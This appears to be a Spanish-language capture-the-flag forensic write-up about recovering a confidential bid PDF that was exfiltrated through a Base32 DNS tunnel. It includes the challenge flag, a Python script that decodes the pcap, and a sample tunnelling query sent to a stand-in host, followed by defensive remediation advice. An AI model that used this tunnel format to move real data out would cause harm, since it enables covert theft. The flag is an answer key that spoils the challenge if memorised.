# Exfiltración de propuesta económica en PDF mediante túnel DNS (*DNS tunneling*) en Base32 (`trafico-oficina.pcap`) — Oficina Gaita

**Flag / Código de apertura del sobre:** `VDP{lote8_n02_3oypj089hhyg36}`

## Resumen

Aunque el cortafuegos de la Oficina Gaita (`192.168.20.1`) bloquea subidas HTTP/HTTPS, correos personales, almacenamiento en la nube y memorias USB, permite consultas DNS salientes (puerto UDP `53`) hacia el exterior a través de su propio resolvedor (`192.168.20.1`), sin inspeccionar ni limitar la entropía, longitud o frecuencia de los subdominios consultados.

En la captura `trafico-oficina.pcap`, entre las **16:10:51 y las 16:17:15 (UTC-05:00, Bogotá)** del viernes **18 de diciembre de 2026**, el computador de diseño (**`192.168.20.37`**) realizó **81 consultas DNS** (correspondientes a **67 fragmentos únicos**, `001-067` a `067-067`) hacia el dominio `sinc.agenda-nube.example` con el formato `<indice>-067.<datos_base32>.sinc.agenda-nube.example`. Al reordenar y decodificar en Base32 los 67 fragmentos, se reconstruye íntegramente el PDF original de 2.010 bytes de la propuesta económica del puente de la Quebrada Honda (`$ 4.604.000.000`), incluyendo el código de apertura del sobre `VDP{lote8_n02_3oypj089hhyg36}`.

---

## Pasos para reproducir

### 1. Contraste explícito: consultas DNS normales vs. exfiltración desde `192.168.20.37`

Inspeccionando las **159 consultas DNS** (UDP puerto destino `53`) en `trafico-oficina.pcap`:

- **Tráfico normal (mayoría desde `192.168.20.22`, recepción):** consultas cortas y puntuales como `intranet.gaita.test`, `licitaciones.gobernacion.example`, `clima-andino.example`, `tipografias.example` (4–12 consultas por dominio).
- **Tráfico anómalo desde el computador de diseño (`192.168.20.37`):** **81 consultas** hacia `sinc.agenda-nube.example` con subdominios largos codificados en Base32 y numeración secuencial `001-067`..`067-067`, por ejemplo:
  ```text
  046-067.7giit2m6jm7b4jjcpf7hmau4kdcdarqy4p33xqotvcdd5g33.sinc.agenda-nube.example
  ```
  Registradas entre `2026-12-18T16:10:51-05:00` y `2026-12-18T16:17:15-05:00`.

### 2. Extraer, reordenar y decodificar los 67 fragmentos Base32 en Python

```python
import base64, re, struct, zlib

data = open('trafico-oficina.pcap', 'rb').read()
off, chunks = 24, {}
while off + 16 <= len(data):
    incl_len = struct.unpack('<I', data[off+8:off+12])[0]
    pkt = data[off+16 : off+16+incl_len]
    off += 16 + incl_len
    if struct.unpack('>H', pkt[12:14])[0] != 0x0800: continue
    ip = pkt[14:]
    ihl = (ip[0] & 0x0f) * 4
    if ip[9] != 17: continue
    udp = ip[ihl:]
    if struct.unpack('>HH', udp[:4])[1] == 53:
        dns = udp[8:]
        i, labels = 12, []
        while i < len(dns) and dns[i] != 0:
            ln = dns[i]
            labels.append(dns[i+1:i+1+ln].decode('latin1'))
            i += 1 + ln
        qname = '.'.join(labels)
        if qname.endswith('.sinc.agenda-nube.example'):
            p = qname.split('.')
            chunks[int(p[0].split('-')[0])] = p[1]

raw_b32 = ''.join(chunks[k] for k in sorted(chunks)).upper()
raw_b32 += '=' * (-len(raw_b32) % 8)
pdf = base64.b32decode(raw_b32)
open('propuesta.pdf', 'wb').write(pdf)
print('Bytes PDF:', len(pdf), 'Cabecera:', pdf[:8])

m = re.search(rb'stream\r?\n(.*?)endstream', pdf, re.S)
print(zlib.decompress(m.group(1)).decode('latin1'))
```

### 3. Contenido recuperado de `propuesta.pdf` (2.010 bytes)

Al abrir `propuesta.pdf` (o descomprimir su flujo `FlateDecode`), se lee el documento completo:

- `Oficina Gaita — Propuesta económica · Puente de la Quebrada Honda`
- `RESERVADA hasta la apertura de sobres, el 23 de diciembre de 2026`
- `Estudios y diseños: $ 412.300.000`
- `Obra: $ 3.905.700.000`
- `Interventoría: $ 286.000.000`
- `Total: $ 4.604.000.000`
- `Podemos bajar hasta $ 4.480.000.000 si hay empate.`
- `Código de apertura del sobre: VDP{lote8_n02_3oypj089hhyg36}`

---

## Impacto

- **Fuga de secreto comercial y fracaso en licitación:** el competidor obtuvo peso por peso el presupuesto de la propuesta (`$ 4.604.000.000`), el margen mínimo de negociación (`$ 4.480.000.000`) y el código de apertura del sobre (`VDP{lote8_n02_3oypj089hhyg36}`), quedando en ventaja decisiva para la apertura del 23 de diciembre.
- **Evasión silenciosa de controles DLP/cortafuegos:** la exfiltración por DNS atravesó el cortafuegos sin activar alertas ni requerir acceso a internet directo desde el navegador.

---

## Remediación sugerida

### Corrección de la causa raíz (red y DNS)

1. **Restringir la resolución DNS saliente desde equipos sensibles (split-DNS / RPZ):**
   - El resolvedor interno (`192.168.20.1`) no debe reenviar arbitrariamente cualquier dominio externo desde el computador de diseño (`192.168.20.37`); aplicar listas blancas de dominios autorizados o bloqueo por categorías/dominios recién registrados (*RPZ / DNS firewall*).
2. **Inspección y detección de túneles DNS (DNS Security / NDR):**
   - Activar detección de anomalías DNS en el cortafuegos o SIEM (subdominios largos, alta entropía en Base32/Base64/hex, alto volumen de consultas `NXDOMAIN` o ráfagas hacia un mismo dominio padre como `sinc.agenda-nube.example`) y bloquear o alertar automáticamente.

### Controles adicionales de defensa en profundidad

3. **Auditar el computador de diseño (`192.168.20.37`):** identificar y erradicar el proceso o malware/script que ejecutó la exfiltración hacia `agenda-nube.example`, y rotar el código de apertura del sobre si el proceso licitatorio aún lo permite.
4. **Aislamiento de red (*air-gap* lógico / VLAN sin salida a Internet):** mantener los equipos que custodian propuestas reservadas en una VLAN sin resolución DNS externa.

---

## Referencias

- **CWE-200:** *Exposure of Sensitive Information to an Unauthorized Actor*
- **MITRE ATT&CK T1048.003:** *Exfiltration Over Alternative Protocol: Exfiltration Over Unencrypted Non-C2 Protocol (DNS)*
